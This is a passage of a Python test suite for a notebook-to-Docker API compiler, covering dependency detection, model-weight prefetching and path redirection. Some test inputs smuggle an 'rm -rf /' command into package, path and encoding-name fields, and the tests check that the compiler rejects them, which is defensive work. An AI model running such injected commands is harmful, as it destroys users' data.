        "graphviz", "libcairo2", "libportaudio2", "libpango-1.0-0", "libpangoft2-1.0-0",
        "default-jre-headless", "ghostscript", "ffmpeg",
    ]
    assert _extract_explicit_apt_packages(["# notebook-to-api: exclude graphviz\nimport graphviz\n"]) == []


def test_imports_of_gitpython_xgboost_pyusb_and_mysqlclient_add_their_apt_packages():
    """python:3.x-slim has no git binary (GitPython fails on import), no
    libgomp (xgboost), no libusb (pyusb), and mysqlclient has no wheel so
    `pip install` fails building it without a compiler and MySQL headers."""
    cells = ["import git\nimport xgboost as xgb\nimport usb.core\nimport MySQLdb\n"]

    assert _extract_explicit_apt_packages(cells) == [
        "git", "libgomp1", "libusb-1.0-0",
        "build-essential", "pkg-config", "default-libmysqlclient-dev",
    ]
    assert _extract_explicit_apt_packages(["# notebook-to-api: exclude git\nimport git\n"]) == []


def test_excluded_and_local_imports_add_no_apt_packages():
    cells = [
        "# notebook-to-api: exclude cv2\nimport cv2\n",
        "# %%writefile magic.py\n# X = 1\n",
        "import magic\nfrom . import pydub\nimport pandas\n",
    ]

    assert _extract_explicit_apt_packages(cells) == []


def test_compiled_dockerfile_installs_libgl_for_opencv(tmp_path):
    from backend.compiler import compile_notebook
    from backend.inspector import inspect_notebook_data

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook, "import cv2\n\ndef ping(x: int) -> int:\n    return x\n"
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "apt-get install" in dockerfile
    assert "libgl1 libglib2.0-0" in dockerfile
    assert inspect_notebook_data(str(notebook), str(out))["apt_packages"] == ["libgl1", "libglib2.0-0"]


def test_colab_drive_mount_is_a_startup_no_op_outside_colab(tmp_path, monkeypatch, capsys):
    import sys

    from backend.compiler import _find_import_time_hazards, compile_notebook

    source = (
        "from google.colab import drive\nimport google.colab.drive\n"
        "drive.mount('/content/drive', force_remount=True)\n"
        "BASE = int(open('/content/drive/MyDrive/base.txt').read())\n"
        "drive.flush_and_unmount()\n\n"
        "def add(a: int) -> int:\n    return BASE + a\n"
    )
    assert not [h for h in _find_import_time_hazards([source]) if h["kind"] == "colab_import"]
    (tmp_path / "base.txt").write_text("40")
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(notebook, source)
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    for name in ("google.colab", "google.colab.drive", "google.colab.userdata"):
        monkeypatch.delitem(sys.modules, name, raising=False)
    monkeypatch.chdir(tmp_path.parent)
    namespace = {"__file__": str(out / "runtime" / "notebook_module.py")}
    exec((out / "runtime" / "notebook_module.py").read_text(), namespace)

    assert namespace["add"](2) == 42
    assert "drive.mount('/content/drive') skipped outside Colab" in capsys.readouterr().out


def test_hub_model_ids_finds_literal_org_name_ids_passed_to_hub_loaders():
    from backend.compiler import hub_model_ids

    cells = [
        "from transformers import AutoModel, AutoTokenizer, pipeline\n"
        "from sentence_transformers import SentenceTransformer\n"
        "tok = AutoTokenizer.from_pretrained('google-bert/bert-base-uncased')\n"
        "model = AutoModel.from_pretrained(pretrained_model_name_or_path='google-bert/bert-base-uncased')\n"
        "clf = pipeline('sentiment-analysis', model='distilbert/sst2')\n"
        "emb = SentenceTransformer('sentence-transformers/all-MiniLM-L6-v2')\n",
        "def load():\n    return pipeline('ner', 'dslim/bert-base-NER')\n",
        "local = AutoModel.from_pretrained('./checkpoints')\n"
        "nested = AutoModel.from_pretrained('models/a/b')\n"
        "up = AutoModel.from_pretrained('../x/y')\n"
        "bare = AutoModel.from_pretrained('gpt2')\n"
        "dyn = AutoModel.from_pretrained(NAME)\n"
        "task_only = pipeline('summarization')\n"
        "quote = AutoModel.from_pretrained(\"o'r/x\")\n",
        "not python (\n",
    ]

    assert hub_model_ids(cells) == [
        "google-bert/bert-base-uncased", "distilbert/sst2",
        "sentence-transformers/all-MiniLM-L6-v2", "dslim/bert-base-NER",
    ]


def test_compiled_dockerfile_prefetches_hub_models_without_failing_the_build(tmp_path):
    from backend.compiler import compile_notebook

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def embed(text: str) -> int:\n"
        "    from sentence_transformers import SentenceTransformer\n"
        "    model = SentenceTransformer('sentence-transformers/all-MiniLM-L6-v2')\n"
        "    return len(text)\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "ENV HF_HOME=/app/.cache/huggingface" in dockerfile
    assert (
        "snapshot_download('sentence-transformers/all-MiniLM-L6-v2')\" \\\n"
        "    || echo \"warning: could not prefetch" in dockerfile
    )
    assert dockerfile.index("RUN pip install") < dockerfile.index("snapshot_download") < dockerfile.index("USER appuser")


def test_dockerfile_without_hub_models_is_unchanged():
    from backend.generator.docker_generator import dockerfile_content

    assert dockerfile_content("g", "3.12", hub_models=[]) == dockerfile_content("g", "3.12")
    assert "HF_HOME" not in dockerfile_content("g", "3.12")


def test_inspect_data_and_compile_summary_report_hub_models_the_dockerfile_prefetches(tmp_path, capsys):
    from backend.inspector import inspect_notebook_data, print_compile_summary

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "from transformers import pipeline\n\n"
        "def classify(text: str) -> str:\n"
        "    return pipeline('sentiment-analysis', model='distilbert/sst2')(text)[0]['label']\n",
    )
    plain = tmp_path / "plain.ipynb"
    _write_notebook_importing(plain, "def add(a: int) -> int:\n    return a\n")

    assert inspect_notebook_data(str(notebook), str(tmp_path / "out"))["hub_models"] == ["distilbert/sst2"]
    assert inspect_notebook_data(str(plain), str(tmp_path / "out"))["hub_models"] == []
    print_compile_summary(str(notebook), str(tmp_path / "out"))
    assert "Hugging Face models (prefetched at build): distilbert/sst2" in capsys.readouterr().out


def test_language_data_packages_finds_spacy_pipelines_and_nltk_downloads():
    from backend.compiler import language_data_packages

    cells = [
        "import spacy\nimport nltk\nfrom nltk import download as fetch\n"
        "nlp = spacy.load('en_core_web_sm')\n"
        "nltk.download('punkt', quiet=True)\n"
        "nltk.download(['stopwords', 'wordnet', 'punkt'])\n"
        "fetch(info_or_id='averaged_perceptron_tagger_eng')\n",
        "def f():\n    return spacy.load(name='de_core_news_md')\n",
        "local = spacy.load('./my_pipeline')\nother = spacy.load(MODEL)\n"
        "bad = nltk.download('punkt; rm -rf /')\nnltk.download()\n"
        "blank = spacy.blank('en')\n",
        "not python (\n",
    ]

    assert language_data_packages(cells) == {
        "spacy": ["en_core_web_sm", "de_core_news_md"],
        "nltk": ["punkt", "stopwords", "wordnet", "averaged_perceptron_tagger_eng"],
        "tiktoken": [], "tiktoken_models": [], "easyocr": [], "gensim": [], "keras": [], "whisper": [], "sklearn": [], "stanza": [], "ultralytics": [], "rembg": [], "open_clip": [],
    }


def test_compiled_dockerfile_installs_spacy_pipelines_and_nltk_data(tmp_path, capsys):
    from backend.compiler import compile_notebook
    from backend.inspector import inspect_notebook_data, print_compile_summary

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "import nltk\nnltk.download('punkt')\n\n"
        "def entities(text: str) -> int:\n"
        "    import spacy\n"
        "    return len(spacy.load('en_core_web_sm')(text).ents)\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "RUN python -m spacy download en_core_web_sm \\\n    || echo" in dockerfile
    assert "RUN python -m nltk.downloader -d /usr/local/share/nltk_data punkt \\\n" in dockerfile
    assert dockerfile.index("RUN pip install") < dockerfile.index("spacy download") < dockerfile.index("USER appuser")
    assert inspect_notebook_data(str(notebook), str(out))["language_data"] == {
        "spacy": ["en_core_web_sm"], "nltk": ["punkt"], "tiktoken": [], "tiktoken_models": [], "easyocr": [], "gensim": [], "keras": [], "whisper": [], "sklearn": [], "stanza": [], "ultralytics": [], "rembg": [], "open_clip": [],
    }
    print_compile_summary(str(notebook), str(out))
    printed = capsys.readouterr().out
    assert "spaCy pipelines (installed at build): en_core_web_sm" in printed
    assert "NLTK data (downloaded at build): punkt" in printed


def test_dockerfile_without_language_data_is_unchanged():
    from backend.generator.docker_generator import dockerfile_content

    empty = {"spacy": [], "nltk": []}
    assert dockerfile_content("g", "3.12", language_data=empty) == dockerfile_content("g", "3.12")


def test_fstring_path_pattern_needs_a_literal_leading_folder():
    import ast as ast_module

    from backend.compiler import _dynamic_path_pattern

    def pattern(expr):
        return _dynamic_path_pattern(ast_module.parse(expr, mode="eval").body)

    assert pattern("f'data/{city}.csv'") == "data/*.csv"
    assert pattern("f'./data/{a}_{b}.json'") == "data/*_*.json"
    assert pattern("f'models/{name}/{v}.pkl'") == "models/*/*.pkl"
    assert pattern("f'{folder}/x.csv'") is None
    assert pattern("f'{name}.csv'") is None
    assert pattern("f'/srv/{x}.csv'") is None
    assert pattern("f'../data/{x}.csv'") is None
    assert pattern("f'data/[{x}].csv'") is None
    assert pattern("'data/x.csv'") is None


def test_compile_ships_and_redirects_fstring_request_time_reads(tmp_path, monkeypatch):
    from backend.compiler import _find_import_time_hazards, compile_notebook

    (tmp_path / "prices").mkdir()
    (tmp_path / "prices" / "paris.txt").write_text("3")
    (tmp_path / "prices" / "rome.txt").write_text("4")
    (tmp_path / "prices" / "notes.md").write_text("not shipped")
    source = (
        "def price(city: str) -> int:\n"
        "    with open(f'prices/{city}.txt') as fh:\n"
        "        return int(fh.read())\n"
    )
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(notebook, source)
    out = tmp_path / "out"

    assert _find_import_time_hazards([source], str(notebook)) == []
    compile_notebook(str(notebook), str(out))

    runtime = out / "runtime"
    assert sorted(p.name for p in (runtime / "prices").iterdir()) == ["paris.txt", "rome.txt"]
    assert "open(_nb_data_path(f'prices/{city}.txt'))" in (runtime / "notebook_module.py").read_text()
    monkeypatch.chdir(tmp_path.parent)
    namespace = {"__file__": str(runtime / "notebook_module.py")}
    exec((runtime / "notebook_module.py").read_text(), namespace)
    assert namespace["price"]("rome") == 4


def test_fstring_request_reads_with_nothing_to_ship_say_why(tmp_path):
    from backend.compiler import _find_import_time_hazards

    notebook = tmp_path / "nb.ipynb"
    (tmp_path / "multi").mkdir()
    (tmp_path / "multi" / "a.txt").write_text("a")
    cells = [
        "def a(x):\n    return open(f'missing/{x}.txt').read()\n"
        "def b(x):\n    return open(\n        f'multi/'\n        f'{x}.txt'\n    ).read()\n"
        "def c(x):\n    return open(f'{x}.txt').read()\n",
    ]

    hazards = _find_import_time_hazards(cells, str(notebook))

    assert [(h["kind"], h["path"], h.get("reason")) for h in hazards] == [
        ("request_read", "missing/*.txt", "no_matches"),
        ("request_read", "multi/*.txt", "not_redirectable"),
    ]


def test_dynamic_path_pattern_covers_joined_and_path_division_reads():
    import ast as ast_module

    from backend.compiler import _dynamic_path_pattern

    def pattern(expr, constants=None):
        return _dynamic_path_pattern(ast_module.parse(expr, mode="eval").body, constants)

    assert pattern("os.path.join('data', name)") == "data/*"
    assert pattern("os.path.join('data', f'{name}.csv')") == "data/*.csv"
    assert pattern("Path('models') / f'{v}.pkl'") == "models/*.pkl"
    assert pattern("Path('models', kind, 'w.bin')") == "models/*/w.bin"
    assert pattern("DATA / f'{x}.json'", {"DATA": "data"}) == "data/*.json"
    assert pattern("os.path.join(root, 'x.csv')") is None
    assert pattern("os.path.join('data', '/etc', name)") is None
    assert pattern("os.path.join('data', 'x.csv')") is None
    assert pattern("Path(name)") is None
    assert pattern("load_path(name)") is None


def test_compile_redirects_joined_path_request_reads(tmp_path, monkeypatch):
    from backend.compiler import _find_import_time_hazards, compile_notebook

    (tmp_path / "rates").mkdir()
    (tmp_path / "rates" / "eur.txt").write_text("2")
    (tmp_path / "rates" / "usd.txt").write_text("3")
    source = (
        "import os\nfrom pathlib import Path\n\n"
        "def rate(code: str) -> int:\n"
        "    return int(open(os.path.join('rates', code + '.txt')).read())\n\n"
        "def doubled(code: str) -> int:\n"
        "    return 2 * int(open(Path('rates') / f'{code}.txt').read())\n"
    )
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(notebook, source)
    out = tmp_path / "out"

    assert _find_import_time_hazards([source], str(notebook)) == []
    compile_notebook(str(notebook), str(out))

    runtime = out / "runtime"
    assert sorted(p.name for p in (runtime / "rates").iterdir()) == ["eur.txt", "usd.txt"]
    monkeypatch.chdir(tmp_path.parent)
    namespace = {"__file__": str(runtime / "notebook_module.py")}
    exec((runtime / "notebook_module.py").read_text(), namespace)
    assert namespace["rate"]("usd") == 3
    assert namespace["doubled"]("eur") == 4


def test_compile_ships_files_an_import_time_dynamic_read_picks(tmp_path, monkeypatch):
    from backend.compiler import _find_import_time_hazards, compile_notebook

    (tmp_path / "regions").mkdir()
    (tmp_path / "regions" / "north.txt").write_text("1")
    (tmp_path / "regions" / "south.txt").write_text("2")
    (tmp_path / "regions" / "readme.md").write_text("not shipped")
    source = (
        "import os\n"
        "TOTALS = {}\n"
        "for region in ['north', 'south']:\n"
        "    TOTALS[region] = int(open(f'regions/{region}.txt').read())\n"
        "EXTRA = open(os.path.join('regions', 'south' + '.txt')).read()\n\n"
        "def total(region: str) -> int:\n"
        "    return TOTALS[region]\n"
    )
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(notebook, source)
    out = tmp_path / "out"

    assert _find_import_time_hazards([source], str(notebook)) == []
    compile_notebook(str(notebook), str(out))

    runtime = out / "runtime"
    # The f-string ships regions/*.txt; the joined `'south' + '.txt'` is a
    # runtime value, so it ships the whole folder (regions/*).
    assert sorted(p.name for p in (runtime / "regions").iterdir()) == [
        "north.txt", "readme.md", "south.txt",
    ]
    monkeypatch.chdir(tmp_path.parent)
    namespace = {"__file__": str(runtime / "notebook_module.py")}
    exec((runtime / "notebook_module.py").read_text(), namespace)
    assert namespace["total"]("south") == 2
    assert namespace["EXTRA"] == "2"


def test_import_time_dynamic_read_matching_nothing_is_a_startup_hazard(tmp_path):
    from backend.compiler import _find_import_time_hazards
    from backend.inspector import startup_warning_lines

    notebook = tmp_path / "nb.ipynb"
    cells = [
        "for m in ['a', 'b']:\n    open(f'months/{m}.csv').read()\n"
        "x = open(f'{prefix}.csv')\n",
    ]

    hazards = _find_import_time_hazards(cells, str(notebook))

    assert [(h["kind"], h["path"], h.get("reason")) for h in hazards] == [
        ("file_read", "months/*.csv", "no_matches"),
    ]
    assert "nothing beside the notebook matches it" in startup_warning_lines(
        {"import_time_hazards": hazards}
    )[0]


def test_multi_line_dynamic_request_read_warning_names_the_supported_forms(tmp_path):
    from backend.compiler import _find_import_time_hazards
    from backend.inspector import startup_warning_lines

    notebook = tmp_path / "nb.ipynb"
    (tmp_path / "rates").mkdir()
    (tmp_path / "rates" / "eur.txt").write_text("2")
    cells = [
        "import os\n"
        "def rate(code):\n"
        "    return open(os.path.join(\n        'rates', code + '.txt'\n    )).read()\n",
    ]

    hazards = _find_import_time_hazards(cells, str(notebook))

    assert [(h["kind"], h["path"], h["reason"]) for h in hazards] == [
        ("request_read", "rates/*", "not_redirectable"),
    ]
    line = startup_warning_lines({"import_time_hazards": hazards})[0]
    assert "inside rate()" in line
    assert "one-line f-string / os.path.join / Path expression with a literal leading folder" in line


def test_torch_weight_prefetches_repeat_literal_weight_loads():
    from backend.compiler import torch_weight_prefetches

    cells = [
        "import torch, torchvision\nfrom torchvision import models\n"
        "from torchvision.models import resnet18, ResNet18_Weights\n"
        "a = torchvision.models.resnet50(weights='DEFAULT')\n"
        "b = models.vgg16(pretrained=True)\n"
        "c = resnet18(weights=ResNet18_Weights.IMAGENET1K_V1)\n"
        "d = models.resnet34()\ne = models.resnet34(weights=None)\n"
        "f = models.resnet34(pretrained=False)\n"
        "g = torch.hub.load('ultralytics/yolov5', 'yolov5s', pretrained=True)\n"
        "h = torch.hub.load(REPO, 'x')\ni = models.resnet50(weights=W)\n"
        "j = torch.hub.load('a/b', 'm', path='$(rm -rf /)')\n"
        "k = models.ResNet(block, layers)\n",
        "def f():\n    return torchvision.models.resnet50(weights='DEFAULT')\n",
        "not python (\n",
    ]

    assert torch_weight_prefetches(cells) == [
        "import torchvision.models as m; m.resnet50(weights='DEFAULT')",
        "import torchvision.models as m; m.vgg16(pretrained=True)",
        "import torchvision.models as m; m.resnet18(weights='ResNet18_Weights.IMAGENET1K_V1')",
        "import torch; torch.hub.load('ultralytics/yolov5', 'yolov5s', pretrained=True)",
    ]


def test_compiled_dockerfile_prefetches_torch_weights_and_inspect_reports_them(tmp_path, capsys):
    from backend.compiler import compile_notebook
    from backend.inspector import inspect_notebook_data, print_compile_summary

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def classify(x: int) -> int:\n"
        "    from torchvision import models\n"
        "    models.resnet50(weights='DEFAULT')\n"
        "    return x\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "ENV TORCH_HOME=/app/.cache/torch" in dockerfile
    assert (
        "RUN python -c \"import torchvision.models as m; m.resnet50(weights='DEFAULT')\" \\\n"
        "    || echo \"warning: could not prefetch weights for:" in dockerfile
    )
    assert dockerfile.index("RUN pip install") < dockerfile.index("TORCH_HOME") < dockerfile.index("USER appuser")
    assert inspect_notebook_data(str(notebook), str(out))["torch_weights"] == [
        "import torchvision.models as m; m.resnet50(weights='DEFAULT')",
    ]
    print_compile_summary(str(notebook), str(out))
    assert "PyTorch weights (prefetched at build): 1 load(s)" in capsys.readouterr().out


def test_dockerfile_without_torch_weights_is_unchanged():
    from backend.generator.docker_generator import dockerfile_content

    assert dockerfile_content("g", "3.12", torch_weights=[]) == dockerfile_content("g", "3.12")


def test_model_weight_files_loaded_by_constructors_are_data_file_reads():
    from backend.compiler import _find_import_time_hazards

    cells = [
        "import cv2\nimport lightgbm as lgb\nimport onnxruntime as ort\n"
        "import tensorflow as tf\nfrom ultralytics import YOLO\n"
        "from gensim.models import KeyedVectors\n"
        "a = ort.InferenceSession('model.onnx')\n"
        "b = ort.InferenceSession(path_or_bytes='kw.onnx')\n"
        "c = YOLO('runs/best.pt')\n"
        "d = YOLO('yolov8n.pt')\n"
        "e = cv2.CascadeClassifier('haar/face.xml')\n"
        "f = cv2.dnn.readNetFromONNX('net.onnx')\n"
        "g = lgb.Booster(model_file='model.txt')\n"
        "h = lgb.Booster(params={'a': 1})\n"
        "i = tf.lite.Interpreter(model_path='m.tflite')\n"
        "j = KeyedVectors.load('vectors.kv')\n"
        "k = Interpreter()\n",
    ]

    assert [(h["call"], h["path"]) for h in _find_import_time_hazards(cells)] == [
        ("ort.InferenceSession", "model.onnx"),
        ("ort.InferenceSession", "kw.onnx"),
        ("YOLO", "runs/best.pt"),
        ("cv2.CascadeClassifier", "haar/face.xml"),
        ("readNetFromONNX", "net.onnx"),
        ("lgb.Booster", "model.txt"),
        ("Interpreter", "m.tflite"),
        ("KeyedVectors.load", "vectors.kv"),
    ]


def test_compile_ships_and_redirects_a_request_time_model_file(tmp_path, monkeypatch):
    from backend.compiler import _find_import_time_hazards, compile_notebook

    (tmp_path / "weights").mkdir()
    (tmp_path / "weights" / "model.onnx").write_text("7")
    source = (
        "class InferenceSession:\n"
        "    def __init__(self, path):\n"
        "        self.value = int(open(path).read())\n\n"
        "def score(x: int) -> int:\n"
        "    return InferenceSession('weights/model.onnx').value * x\n"
    )
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(notebook, source)
    out = tmp_path / "out"

    assert _find_import_time_hazards([source], str(notebook)) == []
    compile_notebook(str(notebook), str(out))

    runtime = out / "runtime"
    assert (runtime / "weights" / "model.onnx").read_text() == "7"
    monkeypatch.chdir(tmp_path.parent)
    namespace = {"__file__": str(runtime / "notebook_module.py")}
    exec((runtime / "notebook_module.py").read_text(), namespace)
    assert namespace["score"](6) == 42


def test_dotenv_keys_from_load_dotenv_become_notebook_env_vars(tmp_path):
    from backend.compiler import _find_notebook_env_vars

    notebook = tmp_path / "nb.ipynb"
    (tmp_path / ".env").write_text(
        "# secrets\nOPENAI_API_KEY=sk-secret-value\nexport DB_URL = postgres://x\n"
        "TIMEOUT=5\nNOTEBOOK_API_KEY=ignored\nnot a line\n"
    )
    (tmp_path / "config").mkdir()
    (tmp_path / "config" / "prod.env").write_text("PROD_TOKEN=abc\n")
    cells = [
        "from dotenv import load_dotenv, dotenv_values\nimport os\n"
        "load_dotenv()\ncfg = dotenv_values('config/prod.env')\n"
        "timeout = int(os.getenv('TIMEOUT', '10'))\n",
    ]

    env_vars = _find_notebook_env_vars(cells, str(notebook))

    assert env_vars == [
        {"name": "DB_URL", "required": True},
        {"name": "OPENAI_API_KEY", "required": True},
        {"name": "PROD_TOKEN", "required": True},
        {"name": "TIMEOUT", "required": False},
    ]
    assert "sk-secret-value" not in repr(env_vars)
    assert _find_notebook_env_vars(cells) == [{"name": "TIMEOUT", "required": False}]
    assert _find_notebook_env_vars(["import os\n"], str(notebook)) == []


def test_dotenv_keys_reach_the_compiled_deployment_files(tmp_path):
    from backend.compiler import compile_notebook, read_notebook_env_vars

    notebook = tmp_path / "nb.ipynb"
    (tmp_path / ".env").write_text("OPENAI_API_KEY=sk-secret-value\n")
    _write_notebook_importing(
        notebook,
        "from dotenv import load_dotenv\nload_dotenv()\n\n"
        "def ping(x: int) -> int:\n    return x\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    assert "OPENAI_API_KEY" in (out / ".env.example").read_text()
    assert "OPENAI_API_KEY" in (out / "docker-compose.yml").read_text()
    assert "sk-secret-value" not in (out / ".env.example").read_text()
    assert not (out / "runtime" / ".env").exists()
    assert read_notebook_env_vars(str(out)) == [{"name": "OPENAI_API_KEY", "required": True}]


def test_uses_tqdm_notebook_detects_the_notebook_bar_imports():
    from backend.compiler import _uses_tqdm_notebook

    assert _uses_tqdm_notebook(["from tqdm.notebook import tqdm\n"])
    assert _uses_tqdm_notebook(["import tqdm.notebook as tn\n"])
    assert _uses_tqdm_notebook(["from tqdm import tqdm_notebook, tnrange\n"])
    assert _uses_tqdm_notebook(["from tqdm import notebook\n"])
    assert not _uses_tqdm_notebook(["from tqdm import tqdm\n", "from tqdm.auto import tqdm\n"])
    assert not _uses_tqdm_notebook(["not python (\n"])


def test_compiled_app_with_tqdm_notebook_bars_starts_without_ipywidgets(tmp_path, monkeypatch):
    import sys

    pytest.importorskip("tqdm")
    if "ipywidgets" in sys.modules or __import__("importlib").util.find_spec("ipywidgets"):
        pytest.skip("ipywidgets installed: the real notebook bar is kept")
    from backend.compiler import compile_notebook

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "from tqdm.notebook import tqdm, trange\nfrom tqdm import tnrange\n"
        "TOTAL = sum(i for i in tqdm(range(4)))\n\n"
        "def count(n: int) -> int:\n"
        "    return TOTAL + sum(1 for _ in trange(n)) + len(list(tnrange(1)))\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    for name in [m for m in sys.modules if m == "tqdm" or m.startswith("tqdm.")]:
        monkeypatch.delitem(sys.modules, name)
    namespace = {"__file__": str(out / "runtime" / "notebook_module.py")}
    exec((out / "runtime" / "notebook_module.py").read_text(), namespace)

    assert namespace["count"](2) == 9


def test_colab_files_download_is_a_no_op_and_upload_is_a_startup_hazard(tmp_path, monkeypatch, capsys):
    import sys

    from backend.compiler import _find_import_time_hazards, compile_notebook
    from backend.inspector import startup_warning_lines

    uploads = [
        "from google.colab import files\nuploaded = files.upload()\n"
        "def f():\n    return files.upload()\n",
        "files.upload()\n",
    ]
    hazards = _find_import_time_hazards(uploads)
    assert [(h["kind"], h["call"], h["cell"]) for h in hazards] == [("colab_upload", "files.upload", 1)]
    assert "opens Colab's browser upload dialog" in startup_warning_lines(
        {"import_time_hazards": hazards}
    )[0]

    source = (
        "from google.colab import files\nimport google.colab.files\n"
        "open('report.csv', 'w').write('a,b')\nfiles.download('report.csv')\n\n"
        "def ping(x: int) -> int:\n    return x\n"
    )
    assert _find_import_time_hazards([source]) == []
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(notebook, source)
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    for name in ("google.colab", "google.colab.files", "google.colab.drive", "google.colab.userdata"):
        monkeypatch.delitem(sys.modules, name, raising=False)
    monkeypatch.chdir(tmp_path)
    namespace = {"__file__": str(out / "runtime" / "notebook_module.py")}
    exec((out / "runtime" / "notebook_module.py").read_text(), namespace)

    assert namespace["ping"](3) == 3
    assert "files.download('report.csv') skipped outside Colab" in capsys.readouterr().out
    with pytest.raises(RuntimeError, match="browser upload dialog"):
        sys.modules["google.colab.files"].upload()


def test_stdin_prompts_inside_functions_are_request_time_hazards():
    from backend.compiler import _find_import_time_hazards
    from backend.inspector import hazard_message

    cells = [
        "import getpass as gp\nfrom getpass import getpass\n"
        "def ask_name():\n    return input('name? ')\n"
        "def login():\n    return getpass('pw: ')\n"
        "def login2():\n    return gp.getpass()\n"
        "def shadowed(input):\n    return input('x')\n"
        "def clean(x):\n    return x\n",
    ]

    hazards = _find_import_time_hazards(cells)

    assert [(h["kind"], h["call"], h["function"]) for h in hazards] == [
        ("request_input", "input", "ask_name"),
        ("request_input", "getpass", "login"),
        ("request_input", "gp.getpass", "login2"),
    ]
    label, what, consequence = hazard_message(hazards[0])
    assert label == "Request-time prompt"
    assert "inside ask_name() prompts on stdin" in what
    assert consequence == "every call to ask_name() will fail or hang"


def test_names_only_set_by_magics_are_startup_hazards():
    from backend.compiler import _find_import_time_hazards
    from backend.inspector import startup_warning_lines
    from backend.parser.notebook_parser import strip_magic_commands

    cells = [strip_magic_commands(cell) for cell in (
        "files = !ls data\nprint(len(files))\n",
        "%%capture out\nprint('quiet')\n",
        "out.show()\n",
        "%store -r model scaler\npreds = model.predict([1])\n",
        "unused = !date\n",
        "rows = !wc -l x\nrows = ['fixed']\nprint(rows)\n",
        "if True:\n    stats = !df\nprint(stats)\n",
    )]

    hazards = [h for h in _find_import_time_hazards(cells) if h["kind"] == "magic_variable"]

    assert [(h["path"], h["call"], h["cell"], h["line"]) for h in hazards] == [
        ("files", "files = !ls data", 1, 1),
        ("out", "%%capture out", 2, 1),
        ("model", "%store -r model scaler", 4, 1),
        ("stats", "stats = !df", 7, 2),
    ]
    assert "`files` is only set by `files = !ls data`" in startup_warning_lines(
        {"import_time_hazards": hazards[:1]}
    )[0]


def test_fetch_commands_inside_shell_cells_are_startup_hazards():
    from backend.compiler import _find_import_time_hazards
    from backend.inspector import startup_warning_lines
    from backend.parser.notebook_parser import strip_magic_commands

    cells = [strip_magic_commands(cell) for cell in (
        "%%bash\nwget https://x/data.csv -O data.csv\nsudo unzip -q x.zip\necho done\n",
        "%%sh\ncurl -L https://x/m.pt -o m.pt\n",
        "%%script bash\ngit clone https://github.com/a/b\n",
        "%%writefile notes.txt\nwget is described here\n",
        "%%html\n<p>curl</p>\n",
    )]

    hazards = [h for h in _find_import_time_hazards(cells) if h["kind"] == "shell_command"]

    assert [(h["call"], h["cell"], h["line"]) for h in hazards] == [
        ("wget", 1, 2), ("unzip", 1, 3), ("curl", 2, 2), ("git", 3, 2),
    ]
    assert "`wget` ran in Jupyter's shell" in startup_warning_lines(
        {"import_time_hazards": hazards[:1]}
    )[0]


def test_installs_inside_shell_cells_reach_requirements_and_apt_packages():
    from backend.compiler import _apt_install_packages, _pip_install_specs
    from backend.parser.notebook_parser import strip_magic_commands

    cells = [strip_magic_commands(cell) for cell in (
        "%%bash\npip install -q requests==2.31.0 && echo ok\n"
        "python -m pip install tqdm\nsudo apt-get install -y ffmpeg\napt install libsndfile1\n",
        "%%sh\npip3 install pyyaml\n",
        "%%writefile setup.sh\npip install not-a-real-dependency\napt-get install nope\n",
        "!pip install numpy\n",
    )]

    specs = _pip_install_specs(cells)
    assert "requests==2.31.0" in specs and "tqdm" in specs and "pyyaml" in specs and "numpy" in specs
    assert "not-a-real-dependency" not in specs
    assert _apt_install_packages(cells) == ["ffmpeg", "libsndfile1"]


def test_tiktoken_encodings_are_prefetched_at_build(tmp_path, capsys):
    from backend.compiler import compile_notebook, language_data_packages
    from backend.inspector import print_compile_summary

    cells = [
        "import tiktoken\nfrom tiktoken import encoding_for_model as efm\n"
        "enc = tiktoken.get_encoding('cl100k_base')\n"
        "m = tiktoken.encoding_for_model('gpt-4o')\n"
        "k = efm(model_name='gpt-3.5-turbo')\n"
        "bad = tiktoken.get_encoding(\"x'; rm -rf /\")\n"
        "dyn = tiktoken.get_encoding(NAME)\n",
    ]
    data = language_data_packages(cells)
    assert data["tiktoken"] == ["cl100k_base"]
    assert data["tiktoken_models"] == ["gpt-4o", "gpt-3.5-turbo"]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "import tiktoken\nENC = tiktoken.get_encoding('o200k_base')\n\n"
        "def count(text: str) -> int:\n    return len(text)\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "ENV TIKTOKEN_CACHE_DIR=/app/.cache/tiktoken" in dockerfile
    assert (
        "RUN python -c \"import tiktoken; tiktoken.get_encoding('o200k_base')\" \\\n"
        "    || echo \"warning: could not prefetch tiktoken encodings\"" in dockerfile
    )
    assert dockerfile.index("TIKTOKEN_CACHE_DIR") < dockerfile.index("USER appuser")
    print_compile_summary(str(notebook), str(out))
    assert "tiktoken encodings (prefetched at build): o200k_base" in capsys.readouterr().out


def test_easyocr_models_are_prefetched_at_build(tmp_path, capsys):
    from backend.compiler import compile_notebook, language_data_packages
    from backend.inspector import print_compile_summary

    cells = [
        "import easyocr\n"
        "a = easyocr.Reader(['en'])\nb = easyocr.Reader(lang_list=['ch_sim', 'en'], gpu=False)\n"
